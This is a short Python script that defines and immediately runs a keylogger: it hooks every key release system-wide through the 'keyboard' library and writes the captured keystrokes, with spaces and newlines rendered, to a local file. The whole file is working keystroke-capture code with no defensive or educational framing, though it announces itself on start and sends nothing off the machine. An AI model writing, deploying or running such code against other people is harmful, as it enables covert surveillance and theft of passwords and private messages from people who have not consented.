import keyboard

class KeyLogger():
    def __init__(self,log_fileName):
        self.f=open(log_fileName,"w")

    def start_log(self):
        print("KeyLogger Active ")
        keyboard.on_release(callback=self.new_key)
        keyboard.wait()

    def new_key(self,event):
        key= event.name
        if key== "space":
            key=" "
        elif key=="enter":
            key=" \n "        
        
        self.f.write(key)
        self.f.flush()
    


kl=KeyLogger("test1.txt")

kl.start_log()





